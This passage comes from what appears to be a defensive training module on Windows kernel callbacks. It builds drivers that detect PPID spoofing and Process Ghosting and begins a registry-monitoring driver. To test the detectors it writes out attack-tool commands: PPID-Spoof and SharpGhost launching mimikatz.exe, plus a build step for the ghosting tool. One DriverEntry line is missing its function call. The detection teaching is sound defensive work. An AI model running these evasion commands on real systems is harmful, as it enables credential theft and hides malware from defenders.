	NTSTATUS status = PsSetCreateProcessNotifyRoutineEx(PcreateProcessNotifyRoutineEx, TRUE);
	if (!NT_SUCCESS(status)) {
		DbgPrint("[-] PsRemoveCreateProcessNotifyRoutineEx failed: %x\n", status);
		return;
	}

	DbgPrint("[+] Process notification routine removed...\n");
}

extern "C" NTSTATUS DriverEntry(
	PDRIVER_OBJECT DriverObject,
	PUNICODE_STRING RegistryPath
)
{
	UNREFERENCED_PARAMETER(RegistryPath);

	NTSTATUS status = (PcreateProcessNotifyRoutineEx, FALSE);
	if (!NT_SUCCESS(status)) {
		DbgPrint("[-] PsSetCreateProcessNotifyRoutineEx failed: %x\n", status);
		return status;
	}

	DriverObject->DriverUnload = DriverUnload;
	DbgPrint("[+] Process notification routine set...\n");

	return status;
}
```

Once compiled, we deploy the driver with the `deploy.ps1` script, which we have chosen to name `PpidMonitor`.

```powershell
PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> .\deploy.ps1 PpidMonitor
```

Once the driver is deployed, we receive a confirmation message indicating that the callback has been successfully set. We then obtain the requested information for each newly created process, including its claimed PPID, the PID of the thread that created it, its image file name and its command line. 

```shell
[+] Process notification routine set...

[*] Parent Process ID : 4564
[*] Process ID of Creating Thread: 4564
[*] Image File Name: \??\C:\Windows\system32\SearchProtocolHost.exe
[*] Command Line: "C:\Windows\system32\SearchProtocolHost.exe" 

[*] Parent Process ID : 4564
[*] Process ID of Creating Thread: 4564
[*] Image File Name: \??\C:\Windows\system32\SearchFilterHost.exe
[*] Command Line: "C:\Windows\system32\SearchFilterHost.exe" 0 840 844 852 8192 848 820 

[*] Parent Process ID : 832
[*] Process ID of Creating Thread: 832
[*] Image File Name: \??\C:\Windows\system32\DllHost.exe
[*] Command Line: C:\Windows\system32\DllHost.exe /Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}
```

Now, we repeat the same steps to trigger the launch of a process with a `spoofed PPID`. The driver immediately terminates the process, and an error message is displayed.

```powershell
PS C:\> PPID-Spoof -ppid 9364 -spawnto "C:\Kernel-Telemetry-Test\Artifacts\mimikatz.exe" -dllpath messagebox.dll
```

An alert message is displayed in WinDbg, notifying us of the anomaly:

```shell
[*] Parent Process ID : 9364
[*] Process ID of Creating Thread: 3248
[*] Image File Name: \??\C:\Windows\System32\notepad.exe
[*] Command Line: 0
	[!] PPID Spoofing Detected !
	[*] Killing Process ...
	[+] Process Killed
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Detecting Parent Process ID (PPID) spoofing aligns with MITRE D3FEND's 
            <a href="https://d3fend.mitre.org/technique/d3f:ProcessLineageAnalysis/">Process Lineage Analysis (D3-PLA)</a> 
            and 
            <a href="https://d3fend.mitre.org/technique/d3f:ProcessSpawnAnalysis/">Process Spawn Analysis (D3-PSA)</a> 
            techniques. D3-PLA involves examining process ancestry to identify anomalies, while D3-PSA focuses on analyzing process spawn attributes.
        </p>
    </div>
</div>

Once the driver is no longer needed, unload it using the `undeploy.ps1` script on the `TEST` machine. Make sure to unload each driver after use to optimize resources and ensure that WinDbg displays only the information relevant to the driver being tested.

```powershell
PS C:\Kernel-Telemetry-Test> undeploy.ps1 PpidMonitor
```

---

## Proces Creation Notification Callback Internals

To understand how this callback is triggered, let's decompile and take a closer look at the kernel-level `NtCreateUserProcess` function, which is called following the system call of the same name. This function handles the creation of a process. It calls the internal `PspInsertThread` function to insert the process's `first thread` once the process data has been initialized:


```cpp
__int64 __fastcall NtCreateUserProcess(_QWORD *a1, _QWORD *a2, int a3, int a4, __int64 a5, __int64 a6, unsigned int a7, unsigned int a8, __int64 a9, __int64 a10, __int64 a11)

{
 
	<SNIP>

	Info = PspInsertThread(v96, v83, (__int64)v116, &v85, v69, v53, (__int64)v117, 0LL, (__int64)v119, v101, *(_OWORD **)&v117[1]);

	<SNIP>
}
```

The `PspInsertThread` function then calls `PspCallProcessNotifyRoutines`, which is responsible for invoking the notification routine to inform all drivers that have registered a notification callback. This also makes it clear that the callback is actually triggered after the first thread of the process has been initialized.


```cpp
__int64 __fastcall PspInsertThread(__int64 a1, __int64 a2, __int64 a3, _DWORD *a4, int a5, _BYTE *a6, __int64 a7, __int64 a8, __int64 a9, _QWORD *a10, _OWORD *a11)
{

  <SNIP>

	if ( (v14 & 2) != 0 )
	{
	  if ( (PerfGlobalGroupMask & 1) != 0 )
		EtwTraceProcess(v12, 769LL);
	  if ( *(_QWORD *)(v12 + 2280) )
		PoEnergyContextStart(v12);
	  if ( (*(_DWORD *)(v12 + 2172) & 1) == 0 || *(_QWORD *)(v12 + 2240) )
		v33 = PspCallProcessNotifyRoutines((_QWORD *)v12, a7, 1);   
	}

  <SNIP>
}
```

The `PspCallProcessNotifyRoutines` function is also called by `PspExitProcess`, the internal function responsible for handling process termination. As a reminder, the process creation notification callback is triggered both when a process is created and when it terminates.

```cpp
__int64 __fastcall PspExitProcess(char a1, __int64 a2)
{

  	<SNIP>
	  
      --CurrentThread->KernelApcDisable;
      PspCallProcessNotifyRoutines((_QWORD *)a2, 0LL, 0);
      result = KeLeaveCriticalRegionThread(CurrentThread);
    }
}
```

When a driver registers a notification callback for process creation or termination, its address is placed in the `PspCreateProcessNotifyRoutine` array. Then, when the corresponding event occurs, the `PspCallProcessNotifyRoutines` function iterates through this array to invoke each registered callback and notify the relevant drivers.


```cpp
__int64 __fastcall PspCallProcessNotifyRoutines(_QWORD *a1, __int64 a2, char a3)
{
  
    <SNIP>
	
      v19 = ExReferenceCallBackBlock((char *)&PspCreateProcessNotifyRoutine + 8 * v18);
      v21 = v19;
      if ( v19 )
      {
        v23 = *(_DWORD *)(v19 + 16);
        if ( !v27 || (v23 & 4) != 0 )
        {
          if ( (v23 & 2) != 0 )
          {
            if ( (_BYTE)v10 )
              (*(void (__fastcall **)(_QWORD *, _QWORD, __int128 *))(v21 + 8))(a1, a1[136], v17);
          }
          else
          {
            LOBYTE(v20) = a3;
            (*(void (__fastcall **)(_QWORD, _QWORD, __int64))(v21 + 8))(a1[168], a1[136], v20);
          }
        }
		
	<SNIP>
}
```

In WinDbg, the addresses of callbacks registered by drivers can be viewed using the `dx` command. This method will be explained in more detail later in this module. Notably, it can be observed that `WdFilter.sys`, a driver belonging to `Windows Defender` suite, also registers a notification callback on process creation/deletion:

```shell
0: kd> dx ((void**[0x40])&nt!PspCreateProcessNotifyRoutine).Where(c => c != 0).Select(c => *(void**)((c & ~0xF) + 8))

	[0]              : 0xfffff8066092aeb0 [Type: void *]
    [1]              : 0xfffff80665126dd0 [Type: void *]
    [2]              : 0xfffff80665b11a10 [Type: void *]
    [3]              : 0xfffff8065f95ba40 [Type: void *]
    [4]              : 0xfffff806662f4da0 [Type: void *]
	
	<SNIP>


0: kd> .printf "%y\n", 0xfffff8066092aeb0
nt!ViCreateProcessCallback (fffff806`6092aeb0)

0: kd> .printf "%y\n", 0xfffff80665126dd0
cng!CngCreateProcessNotifyRoutine (fffff806`65126dd0)

0: kd> .printf "%y\n", 0xfffff80665b11a10
Unable to load image WdFilter.sys, Win32 error 0n2
WdFilter+0x51a10 (fffff806`65b11a10)

0: kd> .printf "%y\n", 0xfffff8065f95ba40
ksecdd!KsecCreateProcessNotifyRoutine (fffff806`5f95ba40)
```


# Hunting Ghost Processes

The second TTP we aim to detect using only the data available in the callback is a recently discovered image-tampering technique known as [Process Ghosting](https://www.elastic.co/blog/process-ghosting-a-new-executable-image-tampering-attack). Initially identified by [@gabriellandau](https://x.com/gabriellandau), this method follows previous evasion techniques like `Process Hollowing`, `Process Doppelgänging`, and `Process Herpaderping`.

`Process Ghosting` is a technique that allows the creation of a process whose memory-mapped image is not backed by a valid executable file. This approach evades detection methods that depend on inspecting the executable file stored on disk.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Process Ghosting is not currently assigned a specific technique ID in the MITRE ATT&CK framework, but it is closely related to 
            <a href="https://attack.mitre.org/techniques/T1055/013/">T1055.013</a> (Process Doppelgänging) under the Defense Evasion tactic.
        </p>
    </div>
</div>

Unlike `Process Hollowing`, which alters a legitimate process post-creation, `Process Ghosting` spawns a process with `no associated image file`. This causes the `FileObject` in the `CreateInfo` structure to be `NULL`, preventing security tools from inspecting or validating the binary at creation time, such as by applying YARA rules verification to the binary's content. 

The following diagram illustrates how this method globally operates:

![Flowchart of a process involving a malicious payload: 1. file123.tmp is created, marked delete-pending, and the payload is copied into it. 2. A new section is created for the file. 3. A process is created from the image section, assigning arguments and variables. 4. A thread is created within the process to execute the payload's entry point. Closing the file handle deletes the file.](images/module-303-037.png)

From a detection standpoint, one simple method to catch this kind of tampering is to verify whether the process's associated executable file is valid. However, we'll take a more straightforward route by looking for anomalies in the `EPROCESS` structure of the ghosted process.

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the testing VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **SharpGhost**: `C:\Kernel-Telemetry-Test\Artifacts\SharpGhost.exe`
- **mimikatz.exe**: `C:\Kernel-Telemetry-Test\Artifacts\mimikatz.exe`

---

[SharpGhosting](https://github.com/Wra7h/SharpGhosting) is a C# implementation of the Process Ghosting technique. It provides a practical way to spawn ghost processes, making it a valuable resource for testing and validating our detection logic.

If needed, We can build the binary using `csc.exe` as shown below, but a compiled version is also available within the module's ressources.

```powershell
PS C:\> C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /out:SharpGhost.exe /unsafe ./*.cs
```

We can then use `SharpGhost.exe` to spawn ghost processes with the following command on the testing machine:

```shell
C:\Kernel-Telemetry-Test\Artifacts> .\SharpGhost.exe -real <Name of the process to ghost>
```

In the following example, we create a ghost process for `mimikatz.exe`:

![PowerShell window running SharpGhost.exe with mimikatz.exe. Shows success messages for creating sections, processes, and threads. File marked as delete on close. Another window displays mimikatz version 2.2.0 with author information.](images/module-303-040.png)

In `System Informer`, a ghosted process appears as an `unnamed` entry with `no executable path` due to the absence of a valid image file.

![Task manager view showing processes: svchost.exe with PIDs 5248, 3564, 844, and conhost.exe with PID 9148. conhost.exe is a child of another process with PID 8464. Displays memory usage and system information at the bottom.](images/module-303-039.png)

Also, no information is shown regarding the identity of the ghosted process:

![Process details window showing file and process information. File details are marked as N/A. Command line shows a temporary file path. Current directory is C:\Windows\System32. Process started 5 minutes and 37 seconds ago. Parent console is conhost.exe (PID 3492), and parent process is non-existent (PID 6700). Tabs include General, Statistics, Performance, and more.](images/module-303-038.png)

Let's investigate further in WinDbg. After obtaining the process's `EPROCESS` structure using its `PID` retrieved from System Informer, we proceed to display the value of the process's `ImageFileName` member. This member provides the name of the file from which the memory mapping was carried out before the process execution:

```shell
0: kd> !process 0n8464 0

PROCESS 0xffffde0b010c9080
<SNIP>


0: kd> dx (char*)((_EPROCESS*)0xffffde0b010c9080)->ImageFileName

(char*)((_EPROCESS*)0xffffde0b010c9080)->ImageFileName                 : 0xffffde0b010c9628 : "tmpD2AC.tmp" [Type: char *]
```

The file name is `tmpD2AC.tmp`, which is the temporary file where the payload was copied before being deleted. Its absence in the file system `is already a notable IOC`, but let’s delve even further.

```shell
0: kd> dx ((_PEB*)0x00cd2000)->ProcessParameters->ImagePathName.Buffer

((_PEB*)0x00cd2000)->ProcessParameters->ImagePathName.Buffer                 : 0x1061670 : "C:\Users\Administrator\AppData\Local\Temp\tmpD2AC.tmp" [Type: wchar_t *]

0: kd> dx ((_PEB*)0x00cd2000)->ProcessParameters->CommandLine.Buffer

((_PEB*)0x00cd2000)->ProcessParameters->CommandLine.Buffer                 : 0x10616c8 : "C:\Users\Administrator\AppData\Local\Temp\tmpD2AC.tmp" [Type: wchar_t *]
```

Similarly, when inspecting the process's PEB, both `ImagePathName` and `CommandLine` also indicate that the executable file behind the process is `tmpD2AC.tmp`.

However, there’s an unusual and uncommon detail: the `ImageFileName` in `SeAuditProcessCreationInfo` contains no string at all, this member holds [auditing information](https://www.geoffchappell.com/studies/windows/km/ntoskrnl/inc/ntos/ps/se_audit_process_creation_info.htm) for process creation. 

```shell
0: kd> dx ((_EPROCESS*)0xffffde0b010c9080)->SeAuditProcessCreationInfo->ImageFileName->Name.Buffer
((_EPROCESS*)0xffffde0b010c9080)->SeAuditProcessCreationInfo->ImageFileName->Name.Buffer : 0x0 [Type: wchar_t *]
```

Let's determine whether other processes have this same characteristic. First, we'll retrieve a list of `all` the processes currently active on the system with `FromListEntry`.

```shell
0: kd> dx @$processList = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)&(nt!PsActiveProcessHead), "nt!_EPROCESS", "ActiveProcessLinks")

	[0x0]            [Type: _EPROCESS]
    [0x1]            [Type: _EPROCESS]
    [0x2]            [Type: _EPROCESS]
	
	<SNIP>
```

Next, let's search for all processes with an empty `ImageFileName` in `SeAuditProcessCreationInfo` using `LINQ operators` in WinDbg:

```shell
0: kd> dx @$processList.Where(p => p.SeAuditProcessCreationInfo->ImageFileName->Name.Length == 0).Select(p => (int)p.UniqueProcessId)

	[0x0]            : 4 [Type: int]
    [0x1]            : 8464 [Type: int]
```

We identify two processes: the legitimate `System.exe` process, whose process ID is always `4`, which exhibits this characteristic, and our ghosted process with ID `8464`. This allows us to detect a ghosted process based on an anomaly in its `EPROCESS` structure.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0"><code>System.exe</code> does doesn't use the standard process creation APIs as it starts very early during boot within the kernel and often doesn't go through the typical security/audit routines like user-mode or service-launched processes do. Because of that, <code>SeAuditProcessCreationInfo</code> is never populated for it.</p>
    </div>
</div>

---

## Kernel Driver Perspective

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>GhostMonitor</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\GhostMonitor.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

Our defensive driver will be fairly simple to implement as well. For each newly created process, we will simply check through a callback function if the `ImageFileName` buffer in `SeAuditProcessCreationInfo` contains a value or if it is empty. If it is empty, we terminate the process, assuming that a process ghosting attempt occurred.

```shell
1: kd> dt _EPROCESS SeAuditProcessCreationInfo.ImageFileName->Name.Buffer

nt!_EPROCESS
   +0x5c0 SeAuditProcessCreationInfo                            : 
      +0x000 ImageFileName                                         : 
         +0x000 Name                                                  : 
            +0x008 Buffer                                                : Ptr64 Wchar	
```

We can use the basic callback function prototype and translate the provided PID from `ProcessId` into an `EPROCESS` structure using the [PsLookupProcessByProcessId](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-pslookupprocessbyprocessid) function.

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
		  Note that we can also use the <code><a href="https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-iogetcurrentprocess">IoGetCurrentProcess</a></code> function or the undocumented <code>PsGetCurrentProcess</code>, which directly returns a pointer to the <code>EPROCESS</code> structure of the calling process.
        </p>
    </div>
</div>

Thus, in our callback, we simply check, just like in WinDbg, whether the process has a valid `SeAuditProcessCreationInfo` structure with a non-null `ImageFileName`. If not, this likely indicates a ghosted process.

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
            We remind that the needed <code>EPROCESS</code> offsets are defined inside the kernel-mode <code>utils.h</code> header file on the development machine (<code>C:\Kernel-Telemetry-Dev\utility\kernel-mode\utils.h</code>).
        </p>
    </div>
</div>

If a process violates our detection criteria, we terminate it, presuming it to be a <code>ghosted process</code>. This approach helps prevent the execution of potentially malicious processes that `lack a valid executable image`:

```cpp
#include "utils.h"

VOID CreateProcessNotifyRoutine(
    HANDLE ParentId,
    HANDLE ProcessId,
    BOOLEAN Create
)
{
    if (Create)
    {
        PEPROCESS Process;

        NTSTATUS status = PsLookupProcessByProcessId(ProcessId, &Process);
        if (!NT_SUCCESS(status))
        {
            DbgPrint("[-] PsLookupProcessByProcessId failed: 0x%X\n", status);
            return;
        }

		SE_AUDIT_PROCESS_CREATION_INFO* SeAuditProcessCreationInfo = (SE_AUDIT_PROCESS_CREATION_INFO*)((PUCHAR)Process + SE_AUDIT_PROCESS_CREATION_INFO_OFFSET);

	  	// Checking if ImageFileName is NULL inside SeAuditProcessCreationInfo
		if (SeAuditProcessCreationInfo->ImageFileName != NULL)
		{
			DbgPrint("[+] Process created: %wZ\n", SeAuditProcessCreationInfo->ImageFileName);
            
			if (SeAuditProcessCreationInfo->ImageFileName->Name.Buffer == NULL)
			{
				DbgPrint("[!] Ghost Process being created ! \n"
					"[*] Process PID : %d\n"
					"[*] Parent PID : %d\n"
					"[*] Killing Process...\n",
					ProcessId,
					ParentId
				);

				if (NT_SUCCESS(TerminateProcess(ProcessId))) {
					DbgPrint("[+] Process terminated !\n");
				}
				else {
					DbgPrint("[-] Failed to terminate process !\n");
				}
			}
			else
			{
				DbgPrint("[+] Process created: %wZ\n", SeAuditProcessCreationInfo->ImageFileName);
			}
		}

		ObDereferenceObject(Process);
    }
}
```

The following code snippet showcases the loading and unloading routines, handling `setting` and `removing` the notification callback:

```cpp
VOID DriverUnload(PDRIVER_OBJECT DriverObject)
{
	UNREFERENCED_PARAMETER(DriverObject);
	PsSetCreateProcessNotifyRoutine(CreateProcessNotifyRoutine, TRUE);
}

extern "C" NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath)
{
    NTSTATUS status;

    UNREFERENCED_PARAMETER(RegistryPath);

    status = PsSetCreateProcessNotifyRoutine(CreateProcessNotifyRoutine, FALSE);
    if (!NT_SUCCESS(status))
    {
		DbgPrint("Failed to set process notify routine\n");
		return status;
    }

    DriverObject->DriverUnload = DriverUnload;

	DbgPrint("Driver loaded successfully \n");
	return STATUS_SUCCESS;
}
```

Using the provided deployment script, we compile and deploy our defensive driver.

```powershell
PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> .\deploy.ps1 GhostMonitor
```

Once the driver is deployed, we try again to spawn a ghosted process with `SharpGhost.exe` to verify if our detection mechanism reacts as expected:

```powershell
PS C:\Kernel-Telemetry-Test\Arteifacts> .\SharpGhost.exe -real .\mimikatz.exe
[*] Real: .\mimikatz.exe
[*] Fake: C:\Users\Administrator\AppData\Local\Temp\tmp4FD4.tmp
[+] File marked as delete on close!
[+] NtCreateSection() success!
[+] NtCreateProcessEx() success!
[+] RtlCreateProcessParametersEx success!
[+] NtCreateThreadEx() success!
```

The ghosted process is instantly terminated, and an alert is generated to notify us of its PID:

```shell
0: kd> g

Driver loaded successfully 

[+] Process created: \Device\HarddiskVolume3\Windows\System32\SearchProtocolHost.exe

[+] Process created: \Device\HarddiskVolume3\Kernel-Telemetry-Test\Artifacts\SharpGhost.exe

[+] Process created: (null)
[!] Ghost Process being created ! 
[*] Process PID : 9740
[*] Parent PID : 1852
[*] Killing Process...
[+] Process terminated !

```

![Console output showing a ghost process being created with PID 5212 and parent PID 7312, followed by process termination. PowerShell window running SharpGhost.exe with mimikatz.exe, showing success messages for creating sections, processes, and threads. File marked as delete on close. Debugger status indicates "BUSY Debuggee is running...".](images/module-303-041.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Analyzing internal process structures, such as verifying the presence of specific kernel-level structures, aligns with MITRE D3FEND's <a href="hhttps://sparta.aerospace.org/countermeasures/d3fend/techniques/D3-PSA">Process Spawn Analysis (D3-PA)</a> technique.</p>
    </div>
</div>

Once we are done with testing, we unload the driver using `undeploy.ps1`.

```powershell
PS C:\Kernel-Telemetry-Test> undeploy.ps1 GhostMonitor
```


# Registry Operations Notification Callbacks

The Windows registry is a key target for malware seeking to [maintain persistence](https://intel471.com/blog/hunting-for-persistence-registry-run-keys-startup-folder/), disable security mechanisms, or gather system information. 


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **QuerySec.exe**: `C:\Kernel-Telemetry-Test\Artifacts\QuerySec.exe`

---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            MITRE ATT&CK defines techniques related to Windows Registry operations under the following identifiers:
        </p>
        <ul class="mb-0">
            <li><a href="https://attack.mitre.org/techniques/T1012/">T1012</a> – Query Registry</li>
            <li><a href="https://attack.mitre.org/techniques/T1112/">T1112</a> – Modify Registry</li>
            <li><a href="https://attack.mitre.org/techniques/T1060/">T1060</a> – Registry Run Keys / Start Folder</li>
        </ul>
    </div>
</div>

The second type of notification we can leverage allows us to monitor registry operations. For each such operation, a callback is triggered, enabling us to take action based on the operation type and the specific registry object involved. According to the documentation, these callbacks are registered using the [CmRegisterCallback](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-cmregistercallback) function and must follow the [EX_CALLBACK_FUNCTION](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nc-wdm-ex_callback_function) prototype.

```cpp
EX_CALLBACK_FUNCTION ExCallbackFunction;

NTSTATUS ExCallbackFunction(
  [in]           PVOID CallbackContext,
  [in, optional] PVOID Argument1,
  [in, optional] PVOID Argument2
)
```

The `CallbackContext` parameter passes context information set by the driver when registering the callback with `CmRegisterCallbackEx`. The optional `Argument1` parameter is a [REG_NOTIFY_CLASS](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ne-wdm-_reg_notify_class) value that `specifies the type of registry operation` and whether the callback is triggered `before` or `after` the action.

The `REG_NOTIFY_CLASS` enum lists various registry operations, all prefixed with `RegNt`, covering both `pre and post-operation` events.

```cpp
typedef enum _REG_NOTIFY_CLASS {
  RegNtDeleteKey,
  RegNtPreDeleteKey,
  RegNtSetValueKey,
  RegNtPreSetValueKey,
  RegNtDeleteValueKey,
  RegNtPreDeleteValueKey,
  RegNtSetInformationKey,
  <SNIP>
```


For instance, the `REG_NOTIFY_CLASS` values `RegNtPostSetValueKey`, `RegNtPreSetValueKey`, and `RegNtSetValueKey` are used to indicate different stages of the operation when a value is being set in a registry key:

1. `RegNtPreSetValueKey` is sent `before` the value is set. It allows for any necessary checks or modifications before the actual operation takes place.
2. `RegNtSetValueKey` is a general notification for the action of setting a value. It doesn't specify whether it is before or after the operation happens.
3. `RegNtPostSetValueKey` is sent `after` the value has been set. It can be used to perform any actions that need to occur once the value has been successfully updated.

The `Argument2` parameter is also optional and `points to a structure containing information specific to the registry operation type`. The structure type varies based on the `REG_NOTIFY_CLASS` value of `Argument1`, providing detailed context for the callback function to handle the registry operation appropriately.

The following table shows the appropriate structure for `Argument2` for each type of event specified for `Argument1`, in addition to the event description:

| Event (``Argument1``)                | Description                                            | Callback Structure (``Argument2``)                     |
|-------------------------|--------------------------------------------------------|--------------------------------------------|
| DeleteKey               | A registry key is being deleted.                       | REG_DELETE_KEY_INFORMATION                 |
| SetValueKey             | A value is being set for a key.                        | REG_SET_VALUE_KEY_INFORMATION              |
| DeleteValueKey          | A value is being deleted from a key.                   | REG_DELETE_VALUE_KEY_INFORMATION           |
| SetInformationKey       | Metadata is being set for a key.                       | REG_SET_INFORMATION_KEY_INFORMATION        |
| RenameKey               | A key is being renamed.                                | REG_RENAME_KEY_INFORMATION                 |
| EnumerateKey            | Subkeys of a key are being enumerated.                 | REG_ENUMERATE_KEY_INFORMATION              |
| EnumerateValueKey       | Values of a key are being enumerated.                  | REG_ENUMERATE_VALUE_KEY_INFORMATION        |
| QueryKey                | A key’s metadata is being read.                        | REG_QUERY_KEY_INFORMATION                  |
| QueryValueKey           | A value in a key is being read.                        | REG_QUERY_VALUE_KEY_INFORMATION            |
| QueryMultipleValueKey   | Multiple values of a key are being queried.            | REG_QUERY_MULTIPLE_VALUE_KEY_INFORMATION   |
| CreateKey               | A new key is being created.                            | REG_CREATE_KEY_INFORMATION                 |
| OpenKey                 | A handle to a key is being opened.                     | REG_OPEN_KEY_INFORMATION                   |
| KeyHandleClose          | A handle to a key is being closed.                     | REG_KEY_HANDLE_CLOSE_INFORMATION           |
| CreateKeyEx             | A key is being created.                                | REG_CREATE_KEY_INFORMATION                 |
| OpenKeyEx               | A thread is trying to open a handle to an existing key.| REG_OPEN_KEY_INFORMATION                   |
| FlushKey                | A key is being written to disk.                        | REG_FLUSH_KEY_INFORMATION                  |
| LoadKey                 | A registry hive is being loaded from a file.           | REG_LOAD_KEY_INFORMATION                   |
| UnLoadKey               | A registry hive is being unloaded.                     | REG_UNLOAD_KEY_INFORMATION                 |

The structures defined above for use with `Argument2` (`REG_XXX_KEY_INFORMATION`) can only be assigned in the case of normal operations or pre-operations. If the operation is a post-operation, a generic structure must be used for `Argument2`, which is `REG_POST_OPERATION_INFORMATION`.

Each of these structures provides information specific to the type of registry operation being performed. For instance, the [`REG_QUERY_KEY_INFORMATION`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ns-wdm-_reg_query_key_information) structure is used when querying a registry key (`QueryKey`). It includes several members that offer detailed information about the queried key. The `Object` member is a pointer to the registry key object. `KeyInformationClass` specifies the type of information being requested. `KeyInformation` is a pointer to a buffer that receives the requested data. `Length` indicates the size of this buffer. `ResultLength` is a pointer to a variable that receives the actual size of the returned data. `CallContext`, `ObjectContext`, and `Reserved` are additional pointers used for internal or context-specific purposes.

```cpp
typedef struct _REG_QUERY_KEY_INFORMATION {
  PVOID                 Object;
  KEY_INFORMATION_CLASS KeyInformationClass;
  PVOID                 KeyInformation;
  ULONG                 Length;
  PULONG                ResultLength;
  PVOID                 CallContext;
  PVOID                 ObjectContext;
  PVOID                 Reserved;
} REG_QUERY_KEY_INFORMATION, *PREG_QUERY_KEY_INFORMATION;
```

Another example is the `REG_CREATE_KEY_INFORMATION` structure, used during the creation of a new registry key. It includes `CompleteName` (the full name of the key), `RootObject`, and `ObjectType` (related to the key's root and type), and `CreateOptions` (key creation settings). `Class` points to a string defining the key class, while `SecurityDescriptor` and `SecurityQualityOfService` manage security settings. `DesiredAccess` and `GrantedAccess` define the requested and assigned permissions. `Disposition` indicates whether the key was newly created or already existed. `ResultObject` points to the resulting key. Other members like `CallContext`, `RootObjectContext`, and `Transaction` are used internally.

```cpp
typedef struct _REG_CREATE_KEY_INFORMATION {
  PUNICODE_STRING CompleteName;
  PVOID           RootObject;
  PVOID           ObjectType;
  ULONG           CreateOptions;
  PUNICODE_STRING Class;
  PVOID           SecurityDescriptor;
  PVOID           SecurityQualityOfService;
  ACCESS_MASK     DesiredAccess;
  ACCESS_MASK     GrantedAccess;
  PULONG          Disposition;
  PVOID           *ResultObject;
  PVOID           CallContext;
  PVOID           RootObjectContext;
  PVOID           Transaction;
  PVOID           Reserved;
} REG_CREATE_KEY_INFORMATION, REG_OPEN_KEY_INFORMATION, *PREG_CREATE_KEY_INFORMATION, *PREG_OPEN_KEY_INFORMATION;
```

<div class="alert alert-warning fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> Even when idle, a Windows system can generate around 20,000 registry operations per minute. This high volume makes performance and scalability critical when monitoring, as processing each operation separately without multithreading can lead to high resource usage and potential instability.
</div>

---

## Monitoring Registry Activity with a Driver

Let's now dive into the core of our implementation by setting up a callback function that will be triggered for every registry-related operation. Before we define this function, we need to register our callback and store a cookie. This cookie acts as a reference that allows us to unregister the callback later if needed.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <a href="https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-cmcallbackgetkeyobjectidex">CmCallbackGetKeyObjectIDEx</a> function is used to retrieve both the unique identifier and the full path of a given registry key object.</p>
    </div>
</div>

In the example below, we focus on two specific cases: `pre-query operations on existing registry keys` and `post-creation of new keys`. We filter events involving keys that contain `\Control\Lsa` or `lsass.exe`. For each of these operations, we log the PID of the process making the request along with its full executable path.


<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>RegistryNotify</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\RegistryNotify.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

```cpp
#include "utils.h"

LARGE_INTEGER cookie;

NTSTATUS callbackRoutine(PVOID CallbackContext, PVOID Argument1, PVOID Argument2) {

	UNREFERENCED_PARAMETER(CallbackContext);

	NTSTATUS status;
	PREG_POST_OPERATION_INFORMATION queryKeyInfo;
	PREG_QUERY_VALUE_KEY_INFORMATION queryValueInfo;
	PCUNICODE_STRING regPath;
	PUNICODE_STRING imageFileName;

	REG_NOTIFY_CLASS notifyClass = (REG_NOTIFY_CLASS)(ULONG_PTR)Argument1;

	switch (notifyClass) {

	case RegNtPostCreateKeyEx:

		queryKeyInfo = (PREG_POST_OPERATION_INFORMATION)Argument2;

		if (queryKeyInfo == NULL) {
			break;
		}

		if (queryKeyInfo->Object == NULL || !MmIsAddressValid(queryKeyInfo->Object)) {
			break;
		}

		status = CmCallbackGetKeyObjectIDEx(
			&cookie,
			queryKeyInfo->Object,
			NULL,
			&regPath,
			0
		);

		if (!NT_SUCCESS(status) || regPath == NULL || regPath->Length == 0 || !MmIsAddressValid(regPath->Buffer)) {
			break;
		}
		else {
			if (UnicodeStringContains((PUNICODE_STRING)regPath, L"\\Control\\Lsa")
				|| UnicodeStringContains((PUNICODE_STRING)regPath, L"LSASS.exe")) {
				if (SeLocateProcessImageName(PsGetCurrentProcess(), &imageFileName) == STATUS_SUCCESS) {
